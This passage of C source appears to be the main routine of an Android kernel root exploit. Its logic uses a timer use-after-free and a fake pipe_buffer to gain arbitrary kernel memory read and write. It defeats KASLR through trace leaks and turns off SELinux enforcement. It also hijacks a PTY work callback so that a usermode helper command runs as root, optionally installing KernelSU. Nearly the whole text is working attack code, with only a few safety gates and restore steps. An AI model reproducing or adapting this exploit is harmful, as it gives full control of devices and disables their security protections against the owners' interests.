    if (argc > 1 && !strcmp(argv[1], "umhproof"))
    {
        umhpipe_mode = 1;
        umhproof_mode = 1;
    }
    if (argc > 1 && !strcmp(argv[1], "umhptyread"))
    {
        umhpipe_mode = 1;
        g_pty_mode = 1;
        g_umh_dry = 1;
    }
    if (argc > 1 && !strcmp(argv[1], "umhptyproof"))
    {
        umhpipe_mode = 1;
        umhproof_mode = 1;
        g_pty_mode = 1;
    }
    if (argc > 1 && !strcmp(argv[1], "umhptyksu"))
    {
        umhpipe_mode = 1;
        g_umh_ksu = 1;
        g_pty_mode = 1;
    }
#ifndef TIMERROOT_UNSAFE_PTY_EXPERIMENT
    if (g_pty_mode)
    {
        logf("[-] PTY research mode is disabled in this build\n");
        return 78;
    }
#endif
#ifndef TIMERROOT_UNSAFE_WORKLIST_EXPERIMENT
    if (umhpipe_mode && !g_pty_mode)
    {
        logf("[-] BZK6 kernel pipe/worklist experiment is disabled "
             "until the worklist race is fixed\n");
        return 78;
    }
#endif
    if (argc > 2 && !strcmp(argv[1], "readaddr"))
    {
        readaddr_mode = 1;
        g_read_addr = strtoull(argv[2], NULL, 0);
    }
    if (argc > 1 && !strcmp(argv[1], "ipctest"))
        ipctest_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "fake"))
        g_fake_stage = 1;
    if (argc > 1 && !strcmp(argv[1], "umh"))
    {
        g_umh_stage = 1;
        /* Route past the real-cred zero-write branch into the UMH branch. */
        g_fake_stage = 1;
    }

    /* Verify the Image-derived page-to-virtual conversion before any pipe
     * experiment. This is arithmetic only and does not access the kernel. */
    {
        const unsigned long long pfn = 0x9af548ULL;
        const unsigned long long page = VMEMMAP_BASE +
            (pfn - (MEMSTART_ADDR >> 12)) * STRUCT_PAGE_SIZE;
        const unsigned long long mapped =
            ((0x00ffffd000000000ULL + (page << 6)) &
             0x00fffffffffff000ULL) | 0xff00000000000000ULL;
        const unsigned long long expected = LINEAR_MAP_BASE + (pfn << 12);

        if (mapped != expected)
        {
            logf("[-] BZK6 page mapping mismatch: %#llx != %#llx\n",
                 mapped, expected);
            return 78;
        }
        if (argc > 1 && !strcmp(argv[1], "mapcheck"))
        {
            logf("[+] BZK6 page mapping: pfn=%#llx page=%#llx "
                 "virtual=%#llx\n", pfn, page, mapped);
            return 0;
        }
    }

    /* Keep the generic route blocked. The separate proof and KSU routes
     * require explicit mode names; the latter verifies staged assets. */
    if (umhpipe_mode && !g_umh_dry && !umhproof_mode && !g_umh_ksu)
    {
        logf("[-] BZK6 root workqueue execution is not ready\n");
        return 78;
    }
    if (umhpipe_mode)
    {
        /* Once a timer node is reclaimed, an ADB/Shizuku hangup must not
         * close the redirected pipe before the restore or held-zombie park. */
        signal(SIGTERM, SIG_IGN);
        signal(SIGHUP, SIG_IGN);
        signal(SIGINT, SIG_IGN);
        (void)setsid();
    }
    atexit(cleanup_calibration_events);

    raw = malloc(48u << 20);
    if (!raw)
        return 1;
    if (argc > 2 && !strcmp(argv[1], "cpu"))
        g_cpu = atoi(argv[2]);

    if (argv[0] && argv[0][0] == '\0')
        _exit(42);
    if (!(ids_only || calibrate_only || pipeleak_mode || umhpipe_mode))
    {
        logf("[-] disabled mode; allowed: ids | calibrate | pipeleak | "
             "umhpipe | umhpipe-ksu\n");
        return 2;
    }
    if (!required_cpus_available())
        return 78;
    if (umhpipe_mode && !g_umh_dry)
    {
        if (unlink(ROOT_PROOF_PATH) != 0 && errno != ENOENT)
        {
            logf("[-] cannot remove old proof file errno=%d\n", errno);
            return 1;
        }
        if (unlink(ROOT_PROOF_TMP) != 0 && errno != ENOENT)
        {
            logf("[-] cannot remove old proof temp file errno=%d\n", errno);
            return 1;
        }
        if (g_umh_ksu &&
            (access(KSU_ACTION_PATH, R_OK) != 0 ||
             (!g_pty_mode && access(KSU_LOADER_PATH, R_OK) != 0)))
        {
            logf("[-] KernelSU handoff assets missing\n");
            return 1;
        }
    }

    {
        struct rlimit rl;

        if (!getrlimit(RLIMIT_NOFILE, &rl))
        {
            rl.rlim_cur = rl.rlim_max;
            if (rl.rlim_cur > 65536)
                rl.rlim_cur = 65536;
            (void)setrlimit(RLIMIT_NOFILE, &rl);
        }
    }

    pin(g_cpu);
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
    trace_stop();
    if (wr(TR "/buffer_size_kb", "4096") != 0)
    {
        logf("[-] cannot set trace buffer errno=%d\n", errno);
        return 1;
    }
    enable_events();
    kick_rss();
    usleep(50000);

    if (pipeleak_mode)
    {
        int pf[2];
        char ch;
        long n;

        g_pipe_addr = g_pipe_bufs = 0;
        g_pipe_info_hits = g_pipe_buf_hits = 0;
        trace_start();
        if (pipe(pf) == 0)
        {
            (void)!write(pf[1], "A", 1);
            (void)!read(pf[0], &ch, 1);
            (void)!write(pf[1], "A", 1);
        }
        usleep(20000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        logf("[pipeleak] n=%ld\n", n);
        if (n > 0)
            scan_pipe_alloc(raw, (size_t)n, getpid());
        logf("[pipeleak] info_hits=%d buf_hits=%d\n",
             g_pipe_info_hits, g_pipe_buf_hits);
        return g_pipe_info_hits == 1 && g_pipe_buf_hits == 1 ? 0 : 1;
    }

    if (ipctest_mode)
    {
        struct
        {
            long mtype;
            char mtext[64];
        } m;
        int q, r, rn;

        memset(&m, 0, sizeof(m));
        errno = 0;
        q = msgget(IPC_PRIVATE, IPC_CREAT | 0600);
        logf("[ipc] msgget=%d errno=%d\n", q, errno);
        if (q >= 0)
        {
            m.mtype = 1;
            memset(m.mtext, 'A', sizeof(m.mtext));
            errno = 0;
            r = msgsnd(q, &m, sizeof(m.mtext), 0);
            logf("[ipc] msgsnd=%d errno=%d\n", r, errno);
            memset(&m, 0, sizeof(m));
            errno = 0;
            rn = msgrcv(q, &m, sizeof(m.mtext), 0, 0);
            logf("[ipc] msgrcv=%d errno=%d type=%ld first=%02x\n",
                 rn, errno, m.mtype, (unsigned char)m.mtext[0]);
            (void)msgctl(q, IPC_RMID, NULL);
        }
        return 0;
    }

    if (discover_page_types(raw) != 0)
        return 1;
    if (ids_only)
        return 0;

    g_base = calibrate_base(raw);
    if (!g_base)
    {
        logf("[-] base calibration failed\n");
        return 1;
    }
    if (calibrate_only)
    {
        logf("[+] CALIBRATE_OK base=%#llx slide=%#llx\n",
             g_base, g_slide);
        return 0;
    }
    prefill_timers(PREFILL_TIMERS);
    set_pipe_events(0);

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = 0;
    if (!umhpipe_mode)
    {
        R = leak_cred(raw, &C, &go_fd, &st_fd, shell_mode,
                      &g_child_task);
        if (!R)
        {
            logf("[-] cred leak failed\n");
            set_pipe_events(1);
            if (g_held)
                park_forever("cred leak failed; zombies held");
            return 1;
        }
        set_pipe_events(1);
        logf("[+] child=%d cred=%#llx target=%#llx\n",
             C, R, R + CRED_UID_OFF);
        if (leak_only)
        {
            close(go_fd);
            close(st_fd);
            kill(C, SIGKILL);
            waitpid(C, NULL, 0);
            logf("[+] leak-only run complete\n");
            if (g_held)
                park_forever("leak-only done; zombies held");
            return 0;
        }
    }
    else
    {
        set_pipe_events(1);
        logf(g_umh_ksu ?
                 "[+] umhpipe-ksu: KernelSU late-load payload selected\n" :
                 "[+] umhpipe: credential mutation path bypassed\n");
    }
    if (g_fake_stage || ksu_mode)
        write_ksu_script();
    if (ensure_pool() != 0)
    {
        logf("[-] insufficient spray sockets\n");
        return 1;
    }
    ensure_raw();
    drain_timers();

    if (g_pty_mode && prepare_pty_port(raw) != 0)
    {
        logf("[-] PTY port preflight failed before UAF\n");
        return 1;
    }

    if (piperead_mode || readwq_mode || readaddr_mode || pipewrite_mode ||
        umhpipe_mode)
    {
        struct plant_res r;
        int pf[2] = {-1, -1};
        int marker_pin_pipe[2] = {-1, -1};
        char ch;
        long n;
        unsigned long long val = 0;
        ssize_t rn;
        int rerr;
        unsigned long long *mark = MAP_FAILED;
        unsigned long long marker_pfn = 0;

        memset(&r, 0, sizeof(r));
        /*
         * Pre-fault the VMA/page-table before the trace, free the data page
         * with MADV_DONTNEED, then let the traced marker write allocate the
         * data page.  The first mm_page_alloc for this pid is therefore the
         * marker page, not a page table or a pipe buffer page.
         */
        mark = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (mark != MAP_FAILED)
        {
            (void)madvise(mark, 0x1000, MADV_DONTFORK);
            *mark = 0xdeadbeefdeadbeefULL;
            (void)madvise(mark, 0x1000, MADV_DONTNEED);
        }
        else
        {
            logf("[-] marker mmap failed errno=%d\n", errno);
            return 1;
        }
        /* vmsplice keeps an extra page reference in a separate, unread pipe.
         * Unlike mlock, that reference prevents compaction from migrating the
         * PFN while the fake pipe_buffer still addresses it by physical page.
         * Create the pipe before the allocation trace so its own allocations
         * cannot be mistaken for the marker data page. */
        if (pipe(marker_pin_pipe) != 0)
        {
            logf("[-] marker pin pipe failed errno=%d\n", errno);
            return 1;
        }
        g_pipe_addr = g_pipe_bufs = 0;
        g_pipe_info_hits = g_pipe_buf_hits = 0;
        trace_start();
        if (mark != MAP_FAILED)
            *mark = 0x1122334455667788ULL;
        {
            struct iovec marker_iov = {
                .iov_base = mark,
                .iov_len = 1,
            };
            ssize_t pinned = vmsplice(marker_pin_pipe[1], &marker_iov, 1, 0);

            if (pinned != 1)
            {
                trace_stop();
                logf("[-] marker vmsplice pin failed n=%zd errno=%d\n",
                     pinned, errno);
                close(marker_pin_pipe[0]);
                close(marker_pin_pipe[1]);
                return 1;
            }
            logf("[+] marker page held by vmsplice pipe\n");
        }
        if (pipe(pf) != 0)
        {
            trace_stop();
            logf("[-] pipe() failed errno=%d\n", errno);
            return 1;
        }
        if (write(pf[1], "A", 1) != 1 ||
            read(pf[0], &ch, 1) != 1 || ch != 'A')
        {
            trace_stop();
            logf("[-] pipe ring prime write/read failed errno=%d\n", errno);
            close(pf[0]);
            close(pf[1]);
            return 1;
        }
        {
            int avail = -1;
            if (ioctl(pf[0], FIONREAD, &avail) != 0 || avail != 0)
            {
                trace_stop();
                logf("[-] pipe ring not empty after read: %d\n", avail);
                close(pf[0]);
                close(pf[1]);
                return 1;
            }
            logf("[+] pipe avail after read=%d\n", avail);
        }
        if (write(pf[1], "A", 1) != 1)
        {
            trace_stop();
            logf("[-] second pipe write failed errno=%d\n", errno);
            close(pf[0]);
            close(pf[1]);
            return 1;
        }
        {
            int avail = -1;
            if (ioctl(pf[0], FIONREAD, &avail) != 0 || avail != 1)
            {
                trace_stop();
                logf("[-] pipe ring state mismatch after write: %d\n",
                     avail);
                close(pf[0]);
                close(pf[1]);
                return 1;
            }
            logf("[+] pipe avail after write2=%d\n", avail);
        }
        usleep(20000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        logf("[+] piperead trace n=%ld\n", n);
        if (n > 0)
            scan_pipe_alloc(raw, (size_t)n, getpid());
        if (g_pipe_info_hits != 1 || g_pipe_buf_hits != 1 ||
            !g_pipe_addr || !g_pipe_bufs)
            park_forever("pipe object/buffer leak failed");
        if (g_pipe_addr < LINEAR_MAP_BASE ||
            g_pipe_addr >= 0xffffffc000000000ULL ||
            g_pipe_bufs < LINEAR_MAP_BASE ||
            g_pipe_bufs >= 0xffffffc000000000ULL)
            park_forever("pipe object/buffer pointer outside direct map");
        if ((g_pipe_addr & 7) || (g_pipe_bufs & 7))
            park_forever("pipe object/buffer pointer misaligned");
        logf("[+] pipe=%#llx fds=%d/%d\n", g_pipe_addr, pf[0], pf[1]);
        {
            unsigned long long upfn = 0;
            unsigned long long cands[16];
            int pc = 0;

            if (n > 0)
                pc = scan_page_alloc_pfns(raw, (size_t)n, getpid(),
                                          cands, 16);
            if (pc > 0)
                upfn = cands[0];
            logf("[+] pipe user pfn=%#llx recs=%d\n", upfn, pc);
            marker_pfn = upfn;
            if ((!upfn || upfn < (MEMSTART_ADDR >> 12)) &&
                !readaddr_mode)
                park_forever("user page pfn leak failed");
            g_pipe_target_page = VMEMMAP_BASE +
                ((upfn - (MEMSTART_ADDR >> 12)) * STRUCT_PAGE_SIZE);
            g_pipe_target_off = 0;
            logf("[+] pipe target page=%#llx\n", g_pipe_target_page);

            /*
             * The first order-0 allocation is not guaranteed to be our
             * marker page (page tables/pipe pages can land first).  Read
             * the marker value back from each candidate through the safe
             * self-parent pipe plant before trusting its pfn.
             */
            if (umhpipe_mode && pc > 0)
            {
                unsigned long long verified = 0;
                {
                    struct plant_res vr;
                    unsigned long long val = 0;
                    ssize_t rn;
                    unsigned long long pfn = cands[0];
                    unsigned long long spage = VMEMMAP_BASE +
                        (pfn - (MEMSTART_ADDR >> 12)) * STRUCT_PAGE_SIZE;

                    g_use_alt_pool = 0;
                    g_pipe_target_page = spage;
                    g_pipe_target_off = 0;
                    g_pipe_write = 0;
                    logf("[+] verify first marker candidate pfn=%#llx\n",
                         pfn);
                    memset(&vr, 0, sizeof(vr));
                    for (int attempt = 1; attempt <= 3 && !vr.ok; attempt++)
                    {
                        int avail = -1;

                        g_pipe_backing_active = 1;
                        logf("[+] marker reclaim attempt %d/3\n", attempt);
                        run_plant(g_pipe_addr + PIPE_INFO_BUF_OFF, 1, 6,
                                  &vr, raw, 0);
                        if (vr.ok)
                        {
                            if (ioctl(pf[0], FIONREAD, &avail) != 0)
                                park_forever("marker pipe state unreadable");
                            logf("[+] marker pipe available=%d\n", avail);
                            if (avail == 0x1000)
                                break;
                            if (avail != 1)
                                park_forever("marker pipe state unexpected");
                            /* A reclaimed page was seen, but pipe->bufs
                             * still points at its original single-byte
                             * buffer. No fake backing is active. */
                            g_pipe_backing_active = 0;
                            drain_spray(0);
                            memset(&vr, 0, sizeof(vr));
                        }
                        else if (vr.retry)
                        {
                            /* A retryable plant was never reaped, so it
                             * never installed a fake pipe backing. */
                            g_pipe_backing_active = 0;
                            memset(&vr, 0, sizeof(vr));
                        }
                        else if (!vr.ok)
                            break;
                    }
                    if (!vr.ok)
                        park_forever("marker candidate plant failed");
                    errno = 0;
                    rn = read(pf[0], &val, sizeof(val));
                    logf("[+] marker candidate read n=%zd val=%#llx\n",
                         rn, val);
                    if (rn == 8 && val == 0x1122334455667788ULL)
                        verified = pfn;
                    else
                        park_forever("first marker candidate mismatch");
                }
                if (!verified)
                    park_forever("marker pfn verify failed");
                marker_pfn = verified;
                logf("[+] marker pfn verified=%#llx\n", marker_pfn);
            }
        }
        g_pipe_self = 0;
        if (umhpipe_mode)
        {
            unsigned long long wq = 0, pwq = 0, pool = 0, val = 0;
            unsigned long long wq2 = 0, pwq2 = 0, pool2 = 0;
            unsigned long long wl_next = 0, wl_prev = 0;
            unsigned int nw = 0, ni = 0;
            unsigned long long mark_va;
            unsigned long long pipe_page;
            unsigned int pipe_off;
            unsigned long long sym_phys, sym_alias;
            unsigned char kb[0x400];
            unsigned char selinux_orig = 0, selinux_check = 0;
            unsigned long long worklist_addr = 0, entry_addr = 0;
            int selinux_changed = 0, work_inserted = 0;
            int bn, berr;

            if (mark == MAP_FAILED || !marker_pfn || !g_slide_set)
                park_forever("umh missing bootstrap state");
            mark_va = LINEAR_MAP_BASE + (marker_pfn << 12);
            pipe_page = g_pipe_addr & ~0xfffULL;
            pipe_off = (unsigned int)
                ((g_pipe_addr + PIPE_INFO_BUF_OFF) & 0xfffULL);
            memset(mark, 0, 0x1000);

            /*
             * Bootstrap: the timer write points pipe->bufs at the timer
             * slab page.  The fake pipe_buffer in that slab page is used
             * for one immediate 8-byte write of mark_va into pipe->bufs.
             * From then on pipe->bufs points at our user page, which is
             * stable, and all reads/writes are done by editing the fake
             * pipe_buffer there from userspace.  No more fragile timer
             * plants are needed.
             */
            user_buf_set((unsigned char *)mark,
                         VMEMMAP_BASE +
                             (((pipe_page - LINEAR_MAP_BASE) >> 12) -
                              (MEMSTART_ADDR >> 12)) * STRUCT_PAGE_SIZE,
                         pipe_off, 0, 0x10);
            g_pipe_target_page =
                VMEMMAP_BASE +
                (((pipe_page - LINEAR_MAP_BASE) >> 12) -
                 (MEMSTART_ADDR >> 12)) * STRUCT_PAGE_SIZE;
            g_pipe_target_off = pipe_off;
            g_pipe_write = 1;
            g_umh_pipe = 0;
            g_use_alt_pool = 1;
            logf("[+] umh bootstrap plant pipe=%#llx page=%#llx off=%#x "
                 "mark=%p markva=%#llx pfn=%#llx\n", g_pipe_addr, pipe_page,
                 pipe_off, mark, mark_va, marker_pfn);
            memset(&r, 0, sizeof(r));
            for (int attempt = 1; attempt <= 3 && !r.ok; attempt++)
            {
                logf("[+] bootstrap reclaim attempt %d/3\n", attempt);
                run_plant(g_pipe_addr + PIPE_INFO_BUF_OFF, 1, 6, &r,
                          raw, 0);
                if (!r.ok && r.retry)
                    memset(&r, 0, sizeof(r));
                else if (!r.ok)
                    break;
            }
            if (!r.ok)
                park_forever("umh bootstrap plant failed");
            errno = 0;
            bn = (int)write(pf[1], &mark_va, sizeof(mark_va));
            berr = errno;
            logf("[+] umh pipe->bufs=%#llx write n=%d errno=%d orig=%#llx\n",
                 mark_va, bn, berr, g_pipe_bufs);
            if (bn != (int)sizeof(mark_va))
                park_forever("umh pipe bufs bootstrap failed");
            /*
             * pipe->bufs now points at the stable user-backed page, so the
             * two temporary reclaimed timer pages are no longer needed.
             */
            g_pipe_backing_active = 0;
            drain_spray(0);
            drain_spray(1);

            /* All following operations use the user-page fake buffer. */
            if (verify_kernel_phys_load(pf[0], (unsigned char *)mark) != 0)
                park_forever("kernel physical Image verification failed");
            if (g_pty_mode)
            {
                unsigned char port[0x98];
                unsigned long long head, tail, func, entry_next, entry_prev;
                unsigned long long sentinel =
                    g_pty_port + PTY_BUF_SENTINEL_OFF;
                unsigned long long entry =
                    g_pty_port + PTY_BUF_WORK_OFF + WORK_ENTRY_OFF;

                if (user_pipe_read_full(pf[0], (unsigned char *)mark,
                                        g_pty_port, port, sizeof(port)) !=
                    (int)sizeof(port))
                    park_forever("PTY port read failed");
                head = *(unsigned long long *)(port + 0x00);
                entry_next = *(unsigned long long *)(port + 0x10);
                entry_prev = *(unsigned long long *)(port + 0x18);
                func = *(unsigned long long *)(port + 0x20);
                tail = *(unsigned long long *)(port + PTY_BUF_TAIL_OFF);
                logf("[pty] head=%#llx tail=%#llx sentinel=%#llx "
                     "entry=%#llx/%#llx expected=%#llx "
                     "func=%#llx expected=%#llx\n",
                     head, tail, sentinel, entry_next, entry_prev, entry,
                     func, FLUSH_TO_LDISC_STATIC + g_slide);
                if (head == sentinel || tail == sentinel ||
                    head != tail || entry_next != entry ||
                    entry_prev != entry ||
                    func != FLUSH_TO_LDISC_STATIC + g_slide)
                    park_forever("PTY port layout/state mismatch");
                if (g_umh_dry)
                {
                    logf("PTY_READ_READY\n");
                    park_forever("PTY preflight complete; reboot required");
                }
                {
                    /* This is a separate proof route. The PTY's own
                     * queue_work publishes its work under the normal pool
                     * lock; no shared worklist link is written here. */
                    struct umh_kernel_data ud;
                    unsigned char original[9 * 8];
                    unsigned long long replacement[9];
                    unsigned char readback[9 * 8];
                    unsigned long long data =
                        mark_va + ROOT_UMH_DATA_OFF;
                    unsigned long long work_state[3] = {0, 0, 0};
                    unsigned char restored_selinux = 0xff;
                    unsigned char zero = 0;
                    char queued = 0;
                    int ready = 0;
                    int holder_unsafe = 0;

                    if (*(unsigned long long *)(port + 0x28) != 0 ||
                        *(unsigned int *)(port + 0x58) != 0)
                        park_forever("PTY buffer lock/priority not idle");
                    memcpy(original, port + 0x20, sizeof(original));
                    memset(&ud, 0, sizeof(ud));
                    snprintf(ud.path, sizeof(ud.path), "%s",
                             ROOT_UMH_PATH);
                    snprintf(ud.arg, sizeof(ud.arg), "%s", "-c");
                    if (snprintf(ud.command, sizeof(ud.command), "%s",
                                 g_umh_ksu ? KSU_UMH_COMMAND :
                                             ROOT_UMH_COMMAND) >=
                        (int)sizeof(ud.command))
                        park_forever("PTY helper command truncated");
                    {
                        unsigned long long completion =
                            data + __builtin_offsetof(
                                       struct umh_kernel_data, completion);
                        unsigned long long path_addr =
                            data + __builtin_offsetof(struct umh_kernel_data,
                                                      path);
                        unsigned long long arg_addr =
                            data + __builtin_offsetof(struct umh_kernel_data,
                                                      arg);
                        unsigned long long command_addr =
                            data + __builtin_offsetof(struct umh_kernel_data,
                                                      command);

                        ud.completion.next =
                            completion + __builtin_offsetof(
                                             struct umh_completion, next);
                        ud.completion.prev = ud.completion.next;
                        ud.argv[0] = path_addr;
                        ud.argv[1] = arg_addr;
                        ud.argv[2] = command_addr;
                    }
                    memcpy((unsigned char *)mark + ROOT_UMH_DATA_OFF, &ud,
                           sizeof(ud));
                    memset(replacement, 0, sizeof(replacement));
                    replacement[0] = UMH_EXEC_WORK_STATIC + g_slide;
                    replacement[1] = data + __builtin_offsetof(
                                          struct umh_kernel_data, completion);
                    replacement[2] = data + __builtin_offsetof(
                                          struct umh_kernel_data, path);
                    replacement[3] = data + __builtin_offsetof(
                                          struct umh_kernel_data, argv);
                    replacement[4] = data + __builtin_offsetof(
                                          struct umh_kernel_data, envp);
                    replacement[7] = UMH_NOFREE_CLEANUP_STATIC + g_slide;
                    if (user_pipe_read_full(
                            pf[0], (unsigned char *)mark,
                            image_static_alias(SELINUX_STATE_STATIC),
                            &selinux_orig, 1) != 1 || selinux_orig > 1)
                        park_forever("PTY SELinux pre-read failed");
                    if (user_pipe_write(pf[1], (unsigned char *)mark,
                                        g_pty_port + 0x20, replacement,
                                        sizeof(replacement)) !=
                        (int)sizeof(replacement))
                        park_forever("PTY callback write incomplete");
                    if (user_pipe_read_full(
                            pf[0], (unsigned char *)mark,
                            g_pty_port + 0x20, readback,
                            sizeof(readback)) !=
                            (int)sizeof(readback) ||
                        memcmp(readback, replacement, sizeof(readback)))
                        park_forever("PTY callback readback mismatch");
                    if (user_pipe_write(pf[1], (unsigned char *)mark,
                                        SELINUX_STATE_STATIC + g_slide,
                                        &zero, 1) != 1)
                        park_forever("PTY SELinux write failed");
                    if (write(g_pty_master, "Q", 1) != 1)
                        park_forever("PTY work queue write failed");
                    logf("[+] PTY work queued through pty_write\n");
                    for (int t = 0; t < (g_umh_ksu ? 900 : 300); t++)
                    {
                        if (((struct umh_kernel_data *)((unsigned char *)mark +
                                                       ROOT_UMH_DATA_OFF))
                                    ->completion.done != 0 &&
                            (!g_umh_ksu || t % 10 == 0) &&
                            (g_umh_ksu ? verify_ksu_control() == 0 :
                                         validate_root_proof()))
                        {
                            ready = 1;
                            break;
                        }
                        if (g_umh_ksu && ksu_install_failed())
                            break;
                        usleep(100000);
                    }
                    if (((struct umh_kernel_data *)((unsigned char *)mark +
                                                   ROOT_UMH_DATA_OFF))
                                ->completion.done == 0)
                        park_forever("PTY helper not completed; reboot required");
                    usleep(100000);
                    if (user_pipe_read_full(pf[0], (unsigned char *)mark,
                                            g_pty_port + PTY_BUF_WORK_OFF,
                                            work_state,
                                            sizeof(work_state)) !=
                            (int)sizeof(work_state) ||
                        (work_state[0] & 1) || work_state[1] != entry ||
                        work_state[2] != entry)
                        park_forever("PTY work still active; reboot required");
                    if (user_pipe_write(pf[1], (unsigned char *)mark,
                                        g_pty_port + 0x20, original,
                                        sizeof(original)) !=
                        (int)sizeof(original))
                        park_forever("PTY original bytes restore failed");
                    if (user_pipe_read_full(
                            pf[0], (unsigned char *)mark,
                            g_pty_port + 0x20, readback,
                            sizeof(readback)) !=
                            (int)sizeof(readback) ||
                        memcmp(readback, original, sizeof(readback)))
                        park_forever("PTY original bytes restore mismatch");
                    close(g_pty_slave);
                    close(g_pty_master);
                    g_pty_slave = g_pty_master = -1;
                    if (user_pipe_write(pf[1], (unsigned char *)mark,
                                        SELINUX_STATE_STATIC + g_slide,
                                        &selinux_orig, 1) != 1 ||
                        user_pipe_read_full(
                            pf[0], (unsigned char *)mark,
                            image_static_alias(SELINUX_STATE_STATIC),
                            &restored_selinux, 1) != 1 ||
                        restored_selinux != selinux_orig)
                        park_forever("PTY SELinux restore failed");
                    if (user_pipe_write(pf[1], (unsigned char *)mark,
                                        g_pipe_addr + PIPE_INFO_BUF_OFF,
                                        &g_pipe_bufs, sizeof(g_pipe_bufs)) !=
                        (int)sizeof(g_pipe_bufs))
                        park_forever("PTY pipe backing restore failed");
                    if (read(pf[0], &queued, 1) != 1 || queued != 'A')
                        park_forever("PTY restored pipe validation failed");
                    close(pf[0]);
                    close(pf[1]);
                    if (ready && g_umh_ksu &&
                        detach_held_zombies_from_adbd())
                    {
                        holder_unsafe = 1;
                        ready = 0;
                    }
                    if (ready && g_umh_ksu)
                        logf(validate_root_proof() ?
                                 "KERNELSU_PROOF_VALIDATED\n" :
                                 "KERNELSU_CONTROL_VALIDATED\n");
                    else if (ready)
                        logf("ROOT_PROOF_VALIDATED\n");
                    else if (holder_unsafe)
                        logf("KERNELSU_HOLDER_UNSAFE\n");
                    else
                        logf(g_umh_ksu ? "KERNELSU_MISSING\n" :
                                           "PTY_HELPER_COMPLETED_WITHOUT_PROOF\n");
                    if (g_held)
                        park_forever("PTY proof done; failed-plant zombies held");
                    return ready ? 0 : 1;
                }
            }
            sym_phys = g_phys_load +
                       (SYSTEM_UNBOUND_WQ_STATIC - KERNEL_VA_BASE);
            sym_alias = LINEAR_MAP_BASE + sym_phys;
            if (user_pipe_read_full(pf[0], (unsigned char *)mark,
                                    sym_alias, &wq, 8) != 8)
                park_forever("umh wq slot read failed");
            logf("[+] umh wq=%#llx\n", wq);
            if (wq < LINEAR_MAP_BASE || wq >= 0xffffffc000000000ULL ||
                (wq & 0x3fULL))
                park_forever("umh bad wq");
            if (user_pipe_read_full(pf[0], (unsigned char *)mark,
                                    wq, kb, 0x200) != 0x200)
                park_forever("umh wq page read failed");
            if (strcmp((char *)kb + WQ_NAME_OFF, "events_unbound") ||
                !(*(unsigned int *)(kb + WQ_FLAGS_OFF) & 0x2U))
                park_forever("umh unexpected workqueue identity");
            pwq = *(unsigned long long *)(kb + WQ_DFL_PWQ_OFF);
            logf("[+] umh pwq=%#llx\n", pwq);
            if (pwq < LINEAR_MAP_BASE || pwq >= 0xffffffc000000000ULL ||
                (pwq & 0xffULL))
                park_forever("umh bad pwq");
            if (user_pipe_read_full(pf[0], (unsigned char *)mark,
                                    pwq, kb, 0x100) != 0x100)
                park_forever("umh pwq page read failed");
            pool = *(unsigned long long *)(kb + 0x00);
            val = *(unsigned long long *)(kb + 0x08);
            if (val != wq)
                park_forever("umh pwq->wq mismatch");
            logf("[+] umh pool=%#llx\n", pool);
            if (pool < LINEAR_MAP_BASE ||
                pool >= 0xffffffc000000000ULL || (pool & 7ULL))
                park_forever("umh bad pool");
            for (int t = 0; t < 6; t++)
            {
                if (user_pipe_read_full(pf[0], (unsigned char *)mark,
                                        pool, kb, 0x80) != 0x80)
                    park_forever("umh pool page read failed");
            /* The app's panic run saw 5 workers / 4 idle here, while a
             * retained manual attempt saw 7 / 7.  Refuse a pool with any
             * active worker.  This reduces exposure but does not lock out
             * a producer that arrives after the snapshot. */
                wl_next = *(unsigned long long *)(kb + POOL_WORKLIST_OFF);
                wl_prev =
                    *(unsigned long long *)(kb + POOL_WORKLIST_OFF + 8);
                nw = *(unsigned int *)(kb + 0x38);
                ni = *(unsigned int *)(kb + 0x3c);
                if (wl_next == pool + POOL_WORKLIST_OFF &&
                    wl_prev == pool + POOL_WORKLIST_OFF &&
                    nw > 0 && ni == nw)
                    break;
                logf("[+] umh pool busy t=%d next=%#llx prev=%#llx "
                     "workers=%u idle=%u\n", t, wl_next, wl_prev, nw, ni);
                usleep(100000);
            }
            logf("[+] umh worklist next=%#llx prev=%#llx workers=%u idle=%u\n",
                 wl_next, wl_prev, nw, ni);
            if (wl_next != pool + POOL_WORKLIST_OFF ||
                wl_prev != pool + POOL_WORKLIST_OFF ||
                nw == 0 || ni != nw)
                park_forever("umh pool busy");

            /*
             * Require a second stable traversal immediately before the
             * write phase.  This does not remove the worklist race, but it
             * rejects stale or misidentified objects.
             */
            usleep(10000);
            if (user_pipe_read_full(pf[0], (unsigned char *)mark,
                                    sym_alias, &wq2, 8) != 8 ||
                wq2 != wq ||
                user_pipe_read_full(pf[0], (unsigned char *)mark,
                                    wq2, kb, 0x200) != 0x200)
                park_forever("umh unstable workqueue slot");
            pwq2 = *(unsigned long long *)(kb + WQ_DFL_PWQ_OFF);
            if (pwq2 != pwq ||
                strcmp((char *)kb + WQ_NAME_OFF, "events_unbound") ||
                user_pipe_read_full(pf[0], (unsigned char *)mark,
                                    pwq2, kb, 0x100) != 0x100)
                park_forever("umh unstable pwq");
            pool2 = *(unsigned long long *)(kb + PWQ_POOL_OFF);
            if (pool2 != pool ||
                *(unsigned long long *)(kb + PWQ_WQ_OFF) != wq ||
                user_pipe_read_full(pf[0], (unsigned char *)mark,
                                    pool2, kb, 0x80) != 0x80)
                park_forever("umh unstable pool");
            if (*(unsigned long long *)(kb + POOL_WORKLIST_OFF) !=
                    pool + POOL_WORKLIST_OFF ||
                *(unsigned long long *)(kb + POOL_WORKLIST_OFF + 8) !=
                    pool + POOL_WORKLIST_OFF ||
                *(unsigned int *)(kb + 0x38) == 0 ||
                *(unsigned int *)(kb + 0x3c) !=
                    *(unsigned int *)(kb + 0x38))
                park_forever("umh pool changed before insertion");

            if (g_umh_dry)
            {
                logf("[+] UMH_DRY_READY wq=%#llx pwq=%#llx pool=%#llx\n",
                     wq, pwq, pool);
                for (;;)
                    sleep(3600);
            }

            /*
             * Fake work/subprocess_info live in the same stable user page.
             * work at +0x100, umh_kernel_data at +0x800, fake pwq at
             * +0xc00; none of them overlaps the pipe_buffer at +0x28.
             */
            {
                unsigned long long work = mark_va + ROOT_UMH_WORK_OFF;
                unsigned long long entry = work + WORK_ENTRY_OFF;
